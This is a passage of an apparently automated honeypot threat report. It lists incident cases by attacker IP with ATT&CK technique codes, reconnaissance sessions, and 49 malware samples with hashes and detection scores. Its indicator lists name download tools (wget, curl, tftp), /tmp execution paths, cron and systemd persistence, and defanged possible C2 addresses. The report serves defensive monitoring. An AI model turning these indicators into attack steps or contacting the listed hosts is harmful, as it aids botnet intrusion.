| IR-9f203aeab86b | HIGH | `2.57.122[.]150` | 2026-12-17 06:04 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-f718d0ef2ab8 | HIGH | `2.57.122[.]150` | 2026-12-17 06:06 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-35e002987b64 | HIGH | `2.57.122[.]150` | 2026-12-17 06:07 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-4b2c89b50037 | HIGH | `2.57.122[.]150` | 2026-12-17 06:08 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-4fb465131d56 | HIGH | `2.57.122[.]150` | 2026-12-17 06:09 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-7635b716fc9f | HIGH | `2.57.122[.]150` | 2026-12-17 06:10 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-e7d3db3301cc | HIGH | `2.57.122[.]150` | 2026-12-17 06:12 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-4299ab75d2a1 | HIGH | `2.57.122[.]150` | 2026-12-17 06:13 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-aae5246f8d6a | HIGH | `2.57.122[.]150` | 2026-12-17 06:14 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-851bca15bf06 | HIGH | `2.57.122[.]150` | 2026-12-17 06:15 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-0400b294d30e | HIGH | `2.57.122[.]150` | 2026-12-17 06:17 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-bcc50664f39e | HIGH | `2.57.122[.]150` | 2026-12-17 06:18 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-8138556c35c1 | HIGH | `2.57.122[.]150` | 2026-12-17 06:19 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-ecd1ce53e956 | HIGH | `2.57.122[.]150` | 2026-12-17 06:20 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-e5350a97c002 | HIGH | `2.57.122[.]150` | 2026-12-17 06:22 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-9fcb5972ff0e | HIGH | `2.57.122[.]150` | 2026-12-17 06:23 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-3e37f3356061 | HIGH | `2.57.122[.]150` | 2026-12-17 06:24 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-95f9b5554f16 | HIGH | `2.57.122[.]150` | 2026-12-17 06:25 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-02ff01153956 | HIGH | `2.57.122[.]150` | 2026-12-17 06:27 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-a69b2e6f9dc0 | HIGH | `2.57.122[.]150` | 2026-12-17 06:28 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-9b3f0f5f43a3 | HIGH | `2.57.122[.]150` | 2026-12-17 06:29 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-4a79ff353a3d | HIGH | `2.57.122[.]150` | 2026-12-17 06:30 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-d09ce3846024 | HIGH | `2.57.122[.]150` | 2026-12-17 06:32 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-2e677499bfe6 | HIGH | `2.57.122[.]150` | 2026-12-17 06:33 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-6568be8a921c | HIGH | `186.194.225[.]25` | 2026-12-17 06:33 | Y | 1 | 0 | `T1078` |
| IR-189de2d13982 | HIGH | `2.57.122[.]150` | 2026-12-17 06:34 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-324f22d65822 | HIGH | `2.57.122[.]150` | 2026-12-17 06:35 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-7feb1ca5f294 | HIGH | `2.57.122[.]150` | 2026-12-17 06:37 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-2df45f265266 | HIGH | `2.57.122[.]150` | 2026-12-17 06:38 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-d6fd7dbe9391 | HIGH | `2.57.122[.]150` | 2026-12-17 06:39 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-65f280fb359e | HIGH | `2.57.122[.]150` | 2026-12-17 06:40 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-5b9f884ed396 | HIGH | `2.57.122[.]150` | 2026-12-17 06:42 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-8dc0b3c52d87 | HIGH | `2.57.122[.]150` | 2026-12-17 06:43 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-d6c2cb5c393e | HIGH | `2.57.122[.]150` | 2026-12-17 06:44 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-acd154e092e7 | HIGH | `2.57.122[.]150` | 2026-12-17 06:45 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-a9080cc55ab9 | HIGH | `2.57.122[.]150` | 2026-12-17 06:47 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-34762519105b | HIGH | `2.57.122[.]150` | 2026-12-17 06:48 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-ee9b2e5dd067 | HIGH | `66.228.53[.]162` | 2026-12-17 06:48 | Y | 3 | 0 | `T1078` |
| IR-c8b6a7efec45 | HIGH | `2.57.122[.]150` | 2026-12-17 06:49 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-edb470a8407f | HIGH | `2.57.122[.]150` | 2026-12-17 06:50 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-280889f542b0 | HIGH | `2.57.122[.]150` | 2026-12-17 06:52 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
_… 142 more priority case(s) in ir_cases.json_

---

## 📡 Reconnaissance Activity — Grouped by Source IP

> Repeated connect/close sessions with no auth success, commands, or downloads.
> Grouped within a 120-minute window per IP to reduce noise.

| IP | Sessions | First Seen | Last Seen | Duration | Login Attempts | TTPs | Severity |
|---|---|---|---|---|---|---|---|
| `186.195.16[.]41` | **4** | 2026-12-17 10:46 | 2026-12-17 16:11 | 6m | 0 | `T1592` | 🟢 LOW |
| `165.22.105[.]175` | **3** | 2026-12-17 03:27 | 2026-12-17 06:10 | 2m | 0 | `T1592` | 🟢 LOW |
| `186.195.16[.]41` | **2** | 2026-12-17 03:13 | 2026-12-17 04:06 | 2m | 0 | `T1592` | 🟢 LOW |
| `186.195.16[.]41` | **2** | 2026-12-17 06:51 | 2026-12-17 08:27 | 2m | 0 | `T1592` | 🟢 LOW |
| `70.32.86[.]195` | **2** | 2026-12-17 14:45 | 2026-12-17 16:30 | 0m | 0 | `T1592` | 🟢 LOW |
| `77.239.124[.]243` | **2** | 2026-12-17 07:06 | 2026-12-17 08:48 | 0m | 1 | `T1110.001 · T1592` | 🟢 LOW |
| `92.118.39[.]50` | **2** | 2026-12-17 10:25 | 2026-12-17 12:01 | 0m | 1 | `T1110.001 · T1592` | 🟢 LOW |
| `102.213.202[.]137` | 1 | 2026-12-17 04:39 | 2026-12-17 04:41 | 120s | 0 | `T1592` | 🟢 LOW |
| `103.203.57[.]11` | 1 | 2026-12-17 16:32 | 2026-12-17 16:32 | 0s | 0 | `T1592` | 🟢 LOW |
| `103.57.207[.]11` | 1 | 2026-12-17 13:37 | 2026-12-17 13:37 | 0s | 0 | `T1592` | 🟢 LOW |
| `104.238.118[.]239` | 1 | 2026-12-17 05:12 | 2026-12-17 05:13 | 48s | 0 | `T1592` | 🟢 LOW |
| `104.238.118[.]239` | 1 | 2026-12-17 11:06 | 2026-12-17 11:08 | 120s | 0 | `T1592` | 🟢 LOW |
| `115.79.192[.]73` | 1 | 2026-12-17 03:31 | 2026-12-17 03:31 | 8s | 0 | `T1592` | 🟢 LOW |
| `118.145.236[.]200` | 1 | 2026-12-17 12:31 | 2026-12-17 12:33 | 120s | 0 | `T1592` | 🟢 LOW |
| `121.130.111[.]3` | 1 | 2026-12-17 05:53 | 2026-12-17 05:53 | 20s | 0 | `T1592` | 🟢 LOW |
| `134.122.106[.]248` | 1 | 2026-12-17 11:04 | 2026-12-17 11:04 | 0s | 0 | `T1592` | 🟢 LOW |
| `138.226.239[.]234` | 1 | 2026-12-17 09:25 | 2026-12-17 09:26 | 21s | 0 | `T1592` | 🟢 LOW |
| `14.103.111[.]16` | 1 | 2026-12-17 09:42 | 2026-12-17 09:44 | 120s | 0 | `T1592` | 🟢 LOW |
| `143.198.68[.]20` | 1 | 2026-12-17 12:57 | 2026-12-17 12:57 | 0s | 0 | `T1592` | 🟢 LOW |
| `143.20.99[.]64` | 1 | 2026-12-17 07:01 | 2026-12-17 07:01 | 1s | 1 | `T1110.001` | 🟢 LOW |
| `166.62.41[.]96` | 1 | 2026-12-17 03:33 | 2026-12-17 03:34 | 44s | 0 | `T1592` | 🟢 LOW |
| `166.62.41[.]96` | 1 | 2026-12-17 15:04 | 2026-12-17 15:04 | 42s | 0 | `T1592` | 🟢 LOW |
| `170.231.237[.]214` | 1 | 2026-12-17 10:33 | 2026-12-17 10:33 | 6s | 0 | `T1592` | 🟢 LOW |
| `178.163.43[.]218` | 1 | 2026-12-17 07:29 | 2026-12-17 07:29 | 0s | 0 | `T1592` | 🟢 LOW |
| `18.116.101[.]220` | 1 | 2026-12-17 04:20 | 2026-12-17 04:20 | 0s | 0 | `T1592` | 🟢 LOW |
| `185.247.137[.]39` | 1 | 2026-12-17 14:00 | 2026-12-17 14:00 | 2s | 0 | `T1592` | 🟢 LOW |
| `186.194.225[.]25` | 1 | 2026-12-17 06:33 | 2026-12-17 06:33 | 0s | 0 | `T1592` | 🟢 LOW |
| `190.112.2[.]6` | 1 | 2026-12-17 15:23 | 2026-12-17 15:23 | 0s | 0 | `T1592` | 🟢 LOW |
| `192.155.90[.]118` | 1 | 2026-12-17 03:33 | 2026-12-17 03:33 | 0s | 0 | `T1592` | 🟢 LOW |
| `193.160.209[.]216` | 1 | 2026-12-17 07:24 | 2026-12-17 07:24 | 0s | 0 | `T1592` | 🟢 LOW |
| `196.251.102[.]78` | 1 | 2026-12-17 04:36 | 2026-12-17 04:36 | 3s | 1 | `T1110.001` | 🟢 LOW |
| `2.57.122[.]150` | 1 | 2026-12-17 05:09 | 2026-12-17 05:09 | 4s | 1 | `T1110.001 · T1592` | 🟢 LOW |
| `20.64.99[.]167` | 1 | 2026-12-17 13:11 | 2026-12-17 13:11 | 10s | 0 | `T1592` | 🟢 LOW |
| `206.42.56[.]78` | 1 | 2026-12-17 04:51 | 2026-12-17 04:51 | 0s | 0 | `T1592` | 🟢 LOW |
| `210.178.145[.]188` | 1 | 2026-12-17 06:59 | 2026-12-17 06:59 | 20s | 0 | `T1592` | 🟢 LOW |
| `211.22.63[.]185` | 1 | 2026-12-17 15:35 | 2026-12-17 15:36 | 30s | 0 | `T1592` | 🟢 LOW |
| `213.177.179[.]91` | 1 | 2026-12-17 15:47 | 2026-12-17 15:47 | 10s | 0 | `T1592` | 🟢 LOW |
| `213.230.87[.]102` | 1 | 2026-12-17 09:34 | 2026-12-17 09:34 | 0s | 0 | `T1592` | 🟢 LOW |
| `3.129.187[.]38` | 1 | 2026-12-17 03:11 | 2026-12-17 03:11 | 0s | 0 | `T1592` | 🟢 LOW |
| `3.129.187[.]38` | 1 | 2026-12-17 09:12 | 2026-12-17 09:13 | 9s | 0 | `T1592` | 🟢 LOW |
| `35.206.151[.]215` | 1 | 2026-12-17 03:24 | 2026-12-17 03:24 | 0s | 0 | `T1592` | 🟢 LOW |
| `35.206.184[.]41` | 1 | 2026-12-17 04:19 | 2026-12-17 04:19 | 0s | 0 | `T1592` | 🟢 LOW |
| `35.210.18[.]235` | 1 | 2026-12-17 03:49 | 2026-12-17 03:49 | 3s | 0 | `T1592` | 🟢 LOW |
| `35.210.203[.]172` | 1 | 2026-12-17 03:37 | 2026-12-17 03:37 | 0s | 0 | `T1592` | 🟢 LOW |
| `35.210.204[.]95` | 1 | 2026-12-17 04:01 | 2026-12-17 04:01 | 0s | 0 | `T1592` | 🟢 LOW |
| `37.122.153[.]73` | 1 | 2026-12-17 08:51 | 2026-12-17 08:51 | 0s | 0 | `T1592` | 🟢 LOW |
| `39.105.56[.]130` | 1 | 2026-12-17 03:19 | 2026-12-17 03:21 | 120s | 0 | `T1592` | 🟢 LOW |
| `40.119.43[.]15` | 1 | 2026-12-17 06:20 | 2026-12-17 06:20 | 9s | 0 | `T1592` | 🟢 LOW |
| `45.141.233[.]74` | 1 | 2026-12-17 07:18 | 2026-12-17 07:19 | 3s | 0 | `T1592` | 🟢 LOW |
| `45.148.10[.]183` | 1 | 2026-12-17 07:37 | 2026-12-17 07:37 | 1s | 1 | `T1110.001 · T1592` | 🟢 LOW |
| `45.148.10[.]61` | 1 | 2026-12-17 13:21 | 2026-12-17 13:21 | 0s | 0 | `T1592` | 🟢 LOW |
| `45.79.115[.]134` | 1 | 2026-12-17 13:41 | 2026-12-17 13:41 | 5s | 0 | `T1592` | 🟢 LOW |
| `47.250.85[.]210` | 1 | 2026-12-17 12:43 | 2026-12-17 12:43 | 0s | 0 | `T1592` | 🟢 LOW |
| `49.0.87[.]123` | 1 | 2026-12-17 14:25 | 2026-12-17 14:25 | 5s | 0 | `T1592` | 🟢 LOW |
| `64.62.197[.]167` | 1 | 2026-12-17 04:17 | 2026-12-17 04:17 | 2s | 0 | `T1592` | 🟢 LOW |
| `65.49.1[.]122` | 1 | 2026-12-17 06:51 | 2026-12-17 06:51 | 0s | 0 | `T1592` | 🟢 LOW |
| `66.132.159[.]115` | 1 | 2026-12-17 14:40 | 2026-12-17 14:40 | 0s | 0 | `T1592` | 🟢 LOW |
| `66.132.172[.]190` | 1 | 2026-12-17 11:18 | 2026-12-17 11:19 | 14s | 0 | `T1592` | 🟢 LOW |
| `66.132.195[.]64` | 1 | 2026-12-17 10:52 | 2026-12-17 10:52 | 15s | 0 | `T1592` | 🟢 LOW |
| `66.132.224[.]83` | 1 | 2026-12-17 06:10 | 2026-12-17 06:11 | 2s | 0 | `T1592` | 🟢 LOW |
| `66.228.53[.]162` | 1 | 2026-12-17 06:48 | 2026-12-17 06:48 | 0s | 0 | `T1592` | 🟢 LOW |
| `76.38.16[.]128` | 1 | 2026-12-17 04:16 | 2026-12-17 04:16 | 14s | 0 | `T1592` | 🟢 LOW |
| `76.39.230[.]12` | 1 | 2026-12-17 04:24 | 2026-12-17 04:24 | 0s | 0 | `T1592` | 🟢 LOW |
| `77.239.124[.]120` | 1 | 2026-12-17 04:05 | 2026-12-17 04:05 | 0s | 0 | `T1592` | 🟢 LOW |
| `77.239.124[.]120` | 1 | 2026-12-17 08:44 | 2026-12-17 08:44 | 0s | 0 | `T1592` | 🟢 LOW |
| `77.239.124[.]120` | 1 | 2026-12-17 10:53 | 2026-12-17 10:53 | 0s | 0 | `T1592` | 🟢 LOW |
| `77.239.124[.]120` | 1 | 2026-12-17 13:17 | 2026-12-17 13:17 | 0s | 0 | `T1592` | 🟢 LOW |
| `77.239.124[.]146` | 1 | 2026-12-17 03:22 | 2026-12-17 03:22 | 1s | 1 | `T1110.001 · T1592` | 🟢 LOW |
| `77.90.185[.]14` | 1 | 2026-12-17 14:15 | 2026-12-17 14:15 | 0s | 0 | `T1592` | 🟢 LOW |
| `8.134.239[.]76` | 1 | 2026-12-17 10:22 | 2026-12-17 10:22 | 0s | 0 | `T1592` | 🟢 LOW |
| `80.94.92[.]179` | 1 | 2026-12-17 13:14 | 2026-12-17 13:14 | 10s | 0 | `T1592` | 🟢 LOW |
| `83.172.42[.]32` | 1 | 2026-12-17 12:14 | 2026-12-17 12:14 | 13s | 0 | `T1592` | 🟢 LOW |
| `83.57.175[.]134` | 1 | 2026-12-17 04:11 | 2026-12-17 04:11 | 12s | 0 | `T1592` | 🟢 LOW |
| `85.155.15[.]188` | 1 | 2026-12-17 11:02 | 2026-12-17 11:02 | 10s | 0 | `T1592` | 🟢 LOW |
| `86.54.31[.]32` | 1 | 2026-12-17 11:08 | 2026-12-17 11:08 | 0s | 0 | `T1592` | 🟢 LOW |
| `87.236.176[.]231` | 1 | 2026-12-17 03:08 | 2026-12-17 03:08 | 2s | 0 | `T1592` | 🟢 LOW |
| `89.248.172[.]12` | 1 | 2026-12-17 11:45 | 2026-12-17 11:45 | 31s | 0 | `T1592` | 🟢 LOW |
| `89.251.171[.]102` | 1 | 2026-12-17 04:39 | 2026-12-17 04:40 | 15s | 0 | `T1592` | 🟢 LOW |
| `92.118.39[.]63` | 1 | 2026-12-17 07:55 | 2026-12-17 07:55 | 5s | 1 | `T1110.001 · T1592` | 🟢 LOW |
| `92.118.39[.]75` | 1 | 2026-12-17 04:30 | 2026-12-17 04:30 | 6s | 1 | `T1110.001 · T1592` | 🟢 LOW |
| `92.118.39[.]78` | 1 | 2026-12-17 13:24 | 2026-12-17 13:24 | 10s | 0 | `T1592` | 🟢 LOW |
| `94.26.88[.]71` | 1 | 2026-12-17 07:21 | 2026-12-17 07:21 | 3s | 0 | `T1592` | 🟢 LOW |
| `94.26.88[.]72` | 1 | 2026-12-17 07:21 | 2026-12-17 07:21 | 3s | 0 | `T1592` | 🟢 LOW |
| `94.26.88[.]73` | 1 | 2026-12-17 07:21 | 2026-12-17 07:21 | 3s | 0 | `T1592` | 🟢 LOW |

---

## 🦠 Malware Analysis Results (49 sample(s))

| File | Type | SHA-256 (short) | Threat Score | Severity | VT Detections |
|---|---|---|---|---|---|
| `0056cc09cf81211b753d79839e3399935a2aa6dd0217232a294f3953b9a7fc26` | ELF Binary (Linux executable) (AArch64 64-bit) | `0056cc09cf81211b...` | 30/100 | 🟢 LOW | **2/75** 🔴 |
| `00b374d5249b32ab298f86c2137962e6bf1f71e03c4db8e3ae169b601480d730` | Python Script | `00b374d5249b32ab...` | 66/100 | 🟡 MEDIUM | **16/73** 🔴 |
| `00deea7003eef2f30f2c84d1497a42c1f375d802ddd17bde455d5fde2a63631f` | ELF Binary (Linux executable) (x86-64 64-bit) | `00deea7003eef2f3...` | 44/100 | 🟡 MEDIUM | **37/75** 🔴 |
| `0136e2f3dda2e48ca15b2bab1027095ca15fb573294e3904a53e6913dfc62ab6` | ELF Binary (Linux executable) (MIPS 32-bit) | `0136e2f3dda2e48c...` | 64/100 | 🟡 MEDIUM | **36/75** 🔴 |
| `01ba4719c80b6fe911b091a7c05124b64eeece964e09c058ef8f9805daca546b` | Unknown binary | `01ba4719c80b6fe9...` | 0/100 | 🟢 LOW | 0/75 ✅ |
| `026cc4f630776e0c9d42905bf3e9b048fda4da68d58c66e4a2e5bb3d8a9d787c` | ELF Binary (Linux executable) (x86-64 64-bit) | `026cc4f630776e0c...` | 31/100 | 🟢 LOW | **4/75** 🔴 |
| `048e374baac36d8cf68dd32e48313ef8eb517d647548b1bf5f26d2d0e2e3cdc7` | ELF Binary (Linux executable) (x86 32-bit) | `048e374baac36d8c...` | 44/100 | 🟡 MEDIUM | **36/75** 🔴 |
| `049a2ed3406e7c70ce358c108d1f57001d6f2f1f924215f06d9e43b6c213f62b` | ELF Binary (Linux executable) (ARM 32-bit) | `049a2ed3406e7c70...` | 42/100 | 🟡 MEDIUM | **30/75** 🔴 |
| `04fcb4584d4de9deb015261bed95adfe0ac7e399503cff848908c1675e196148` | Bash Script | `04fcb4584d4de9de...` | 57/100 | 🟡 MEDIUM | **18/75** 🔴 |
| `0583d9e18684b6297a1219d34dd99c1045658f58c3e9a74ca060d8499a5a0439` | Shell Script | `0583d9e18684b629...` | 70/100 | 🔴 HIGH | **2/75** 🔴 |
| `05af569c3595b01e0724bc96c989105467952fd22a8681a716cfa22ec070d78c` | ELF Binary (Linux executable) (unknown (e_machine=0x04) 32-bit) | `05af569c3595b01e...` | 84/100 | 🔴 HIGH | **37/75** 🔴 |
| `062ba629c7b2b914b289c8da0573c179fe86f2cb1f70a31f9a1400d563c3042a` | ELF Binary (Linux executable) (x86-64 64-bit) | `062ba629c7b2b914...` | 43/100 | 🟡 MEDIUM | **33/75** 🔴 |
| `06901d0a279cc5a062c5de6903102edbcface166424935b01d984580c3d7a928` | Bash Script | `06901d0a279cc5a0...` | 50/100 | 🟡 MEDIUM | Not in VT |
| `072cdf382cce83bc1a59d196a09b6dd1beca38a7a697f30f826633c836952442` | Bash Script | `072cdf382cce83bc...` | 57/100 | 🟡 MEDIUM | **19/75** 🔴 |
| `07c0a0af63dde8dc2e36dc58b630dcad6563263e992877aaa704530afb8a5656` | ELF Binary (Linux executable) (ARM 32-bit) | `07c0a0af63dde8dc...` | 86/100 | 🔴 HIGH | **40/75** 🔴 |
| `0886e17b38d09ef7b0855a2394dd33454939edb3f33a43096c93e0dccfe6a81c` | ELF Binary (Linux executable) (x86-64 64-bit) | `0886e17b38d09ef7...` | 34/100 | 🟢 LOW | **10/75** 🔴 |
| `094d2147548839ba5ed36d884983aaf14bd7ae650095dec96a1cf537d3b23b48` | ELF Binary (Linux executable) (x86-64 64-bit) | `094d2147548839ba...` | 45/100 | 🟡 MEDIUM | **39/74** 🔴 |
| `09591253a95411d60c2b0d5384924aa7cafbceec1467c951c6bbb1655d748f0b` | ELF Binary (Linux executable) (unknown (e_machine=0x5d) 32-bit) | `09591253a95411d6...` | 86/100 | 🔴 HIGH | **41/75** 🔴 |
| `0964db06ea15cd9f97028f20c8dc86c1f8a409c8e9d5101ef93f054f7e4cd5e9` | ELF Binary (Linux executable) (ARM 32-bit) | `0964db06ea15cd9f...` | 30/100 | 🟢 LOW | Not in VT |
| `0b5fec6e8ed11eb6d3e389cc82184d2f15121e35e4c56f1570af01230cb2d84b` | Unknown binary | `0b5fec6e8ed11eb6...` | 0/100 | 🟢 LOW | Not in VT |
| `0c082e5b76630d08145c7badd020060e0ce50e333a9f28d39fe15ad6afc49d77` | Bash Script | `0c082e5b76630d08...` | 57/100 | 🟡 MEDIUM | **18/75** 🔴 |
| `0c99433c7d433d65ab890dcee20b330f262379d532bc76f91e18f09ecfa5fb54` | Shell Script | `0c99433c7d433d65...` | 30/100 | 🟢 LOW | 0/75 ✅ |
| `0cd01e621dce7d42e6d6db50ef3e16170e3b737586863ec600826c7b0d3ed423` | Unknown binary | `0cd01e621dce7d42...` | 0/100 | 🟢 LOW | Not in VT |
| `0db4656687a425c47d19000db866db52c7e415dbfaf6b5c651adcb9275ab23ca` | Unknown binary | `0db4656687a425c4...` | 0/100 | 🟢 LOW | 0/75 ✅ |
| `0dc95fb4077cce0bff19aa1a77109d059dff6503bbf6c1b0dd2f41fc0a4c88e7` | Unknown binary | `0dc95fb4077cce0b...` | 0/100 | 🟢 LOW | 0/75 ✅ |
| `0de787cffbec4dcc42e0ecd9491795c7dfe8fe4a955cb67a87544d5c36070982` | ELF Binary (Linux executable) (x86-64 64-bit) | `0de787cffbec4dcc...` | 43/100 | 🟡 MEDIUM | **34/75** 🔴 |
| `0fad00ddec16b67f3131aa4efffbe32d78fca178407895920b7549667d7bbfbf` | Bash Script | `0fad00ddec16b67f...` | 70/100 | 🔴 HIGH | **25/75** 🔴 |
| `107a9bfb3d0bb71a33ae17a9eac844a7a7562270a09b5ccce608a78316df0222` | ELF Binary (Linux executable) (x86 32-bit) | `107a9bfb3d0bb71a...` | 35/100 | 🟢 LOW | **13/75** 🔴 |
| `11707e3902992c8e20e19de09cbc78381e43234c4560a706a031fe01ce7e96fb` | ELF Binary (Linux executable) (x86-64 64-bit) | `11707e3902992c8e...` | 44/100 | 🟡 MEDIUM | **37/75** 🔴 |
| `12de77bef9500e41c76a2200bc6fa712e7e3fc188dfdd92a764a22c3421b7208` | ELF Binary (Linux executable) (x86-64 64-bit) | `12de77bef9500e41...` | 44/100 | 🟡 MEDIUM | **35/75** 🔴 |
| `13960b7e69159907f67f84ce6398d29f73686602ef2c36d837237288f4fe8785` | Bash Script | `13960b7e69159907...` | 58/100 | 🟡 MEDIUM | **20/75** 🔴 |
| `155f0ec763ff3db0f48796e55d1401620dd739d66ab88a8dd78d8fae18cfc79f` | Shell Script | `155f0ec763ff3db0...` | 56/100 | 🟡 MEDIUM | **15/75** 🔴 |
| `16254f69dc7011bdd51beb489af5e9825959e4098e565332da99f8cb58b7a76e` | ELF Binary (Linux executable) (x86 32-bit) | `16254f69dc7011bd...` | 30/100 | 🟢 LOW | **1/75** 🔴 |
| `163cb287fd8f81c13901eb4ddaea2db326213f4d2095e0e64321b9afd8300480` | ELF Binary (Linux executable) (x86 32-bit) | `163cb287fd8f81c1...` | 36/100 | 🟢 LOW | **15/75** 🔴 |
| `16d3440fcc067823afc44dcbccea9fbbc2f8c68ae53b7aea45f9adff4c127086` | Bash Script | `16d3440fcc067823...` | 65/100 | 🟡 MEDIUM | **14/72** 🔴 |
| `183fb8e38eeb1160f392f6d3c473752bc5b183a5c744f23a31dcc5ae2fda87f5` | Bash Script | `183fb8e38eeb1160...` | 83/100 | 🔴 HIGH | **31/70** 🔴 |
| `1858c51b58e913ca8d868ea94493ad1c74fad15ce283d94c10c22ceb3e92541d` | ELF Binary (Linux executable) (AArch64 64-bit) | `1858c51b58e913ca...` | 42/100 | 🟡 MEDIUM | **32/75** 🔴 |
| `187b67e5e2116293144f4009b1f224ed09eea924dd4ade00741a66792a63b45a` | ELF Binary (Linux executable) (x86-64 64-bit) | `187b67e5e2116293...` | 44/100 | 🟡 MEDIUM | **37/75** 🔴 |
| `1913ed2ad175632b1b75e99bf5e291f551302b16dea51df318379e77a36f1ce9` | ELF Binary (Linux executable) (MIPS 32-bit) | `1913ed2ad175632b...` | 86/100 | 🔴 HIGH | **42/75** 🔴 |
| `1946ee7ec655de32199ce87390699db1e18d80438bdf01f3b813a929e5cce4e6` | ELF Binary (Linux executable) (MIPS 32-bit) | `1946ee7ec655de32...` | 58/100 | 🟡 MEDIUM | **45/75** 🔴 |
| `197c74408e15bd1168105f564f96aace4fd4819961b724630bf5a6be4878daf8` | Bash Script | `197c74408e15bd11...` | 70/100 | 🔴 HIGH | **27/75** 🔴 |
| `19e78c00d07f011fcb708ffb12f8dd2fd0f1e57faaf21129b53c7f68ae611e60` | ELF Binary (Linux executable) (x86-64 64-bit) | `19e78c00d07f011f...` | 45/100 | 🟡 MEDIUM | **39/75** 🔴 |
| `1b3d42e9c13d4d3c0ac6b6aa1584d060b3bc354936be815e12c9a243a470c7f3` | Shell Script | `1b3d42e9c13d4d3c...` | 52/100 | 🟡 MEDIUM | **5/74** 🔴 |
| `1bc1c784057dc4e36fcc913fe03b1f0cae8474063b486ae3443b9ef8bced9548` | Bash Script | `1bc1c784057dc4e3...` | 50/100 | 🟡 MEDIUM | Not in VT |
| `1bd3745a4f9043ead807d7777669b0dbf5b56985e5b3dd9d7cff8384154ea4a8` | ELF Binary (Linux executable) (x86-64 64-bit) | `1bd3745a4f9043ea...` | 45/100 | 🟡 MEDIUM | **40/76** 🔴 |
| `1c847d3bd3ef4bf7e21a7091f1479e0e2ca432585ebea996653845b9adfb150e` | ELF Binary (Linux executable) (x86-64 64-bit) | `1c847d3bd3ef4bf7...` | 46/100 | 🟡 MEDIUM | **40/75** 🔴 |
| `1d64be0ba1bd9924c3e29ae460db9407e4e33afeb864c9e39377ae4a87fa09db` | Shell Script | `1d64be0ba1bd9924...` | 72/100 | 🔴 HIGH | **7/75** 🔴 |
| `1e5e56d2ffc990b1dd966e12a02d89d7dcad92c2f23c34834fbfa8c792d56520` | Unknown binary | `1e5e56d2ffc990b1...` | 22/100 | 🟢 LOW | **30/75** 🔴 |
| `1e70b63472772e3f5092ffe9c3573470e73590e6ab6d93fdcede1d368a5fd72d` | Bash Script | `1e70b63472772e3f...` | 60/100 | 🟡 MEDIUM | **27/75** 🔴 |

**Suspicious Indicators — HIGH Severity Samples:**

_`0583d9e18684b6297a1219d34dd99c1045658f58c3e9a74ca060d8499a5a0439` (0583d9e18684b6297a1219d3...)_
- `Download via wget` — `wget`
- `Download via curl` — `curl`
- `Download via TFTP` — `tftp`
- `Hardware recon` — `cat /proc/cpuinfo`

_`05af569c3595b01e0724bc96c989105467952fd22a8681a716cfa22ec070d78c` (05af569c3595b01e0724bc96...)_
- `Download via wget` — `wget`
- `Download via curl` — `curl`
- `Execution from /tmp` — `/tmp/.kworker`
- `chmod +x (make executable)` — `chmod +x`
- `Cron persistence` — `crontab`
- `RC script persistence` — `/etc/rc.`
- `Systemd persistence` — `systemctl enable`
- `IP:Port (possible C2)` — `64.89.161[.]96:55487`

_`07c0a0af63dde8dc2e36dc58b630dcad6563263e992877aaa704530afb8a5656` (07c0a0af63dde8dc2e36dc58...)_
- `Download via wget` — `wget`
- `Download via curl` — `curl`
- `Execution from /tmp` — `/tmp/bot`
- `chmod +x (make executable)` — `chmod +x`
- `Cron persistence` — `crontab`
- `RC script persistence` — `/etc/rc.`
- `Systemd persistence` — `systemctl enable`
- `IP:Port (possible C2)` — `64.89.160[.]222:55487`

_`09591253a95411d60c2b0d5384924aa7cafbceec1467c951c6bbb1655d748f0b` (09591253a95411d60c2b0d53...)_
- `Download via wget` — `wget`
- `Download via curl` — `curl`
- `Download via TFTP` — `tftp`
- `Download via ftpget` — `ftpget`
- `Execution from /tmp` — `/tmp/condi`
- `IP:Port (possible C2)` — `255.255.255[.]255:1900`

_`0fad00ddec16b67f3131aa4efffbe32d78fca178407895920b7549667d7bbfbf` (0fad00ddec16b67f3131aa4e...)_
- `Download via wget` — `wget`
- `Download via curl` — `curl`
- `chmod +x (make executable)` — `chmod +x`

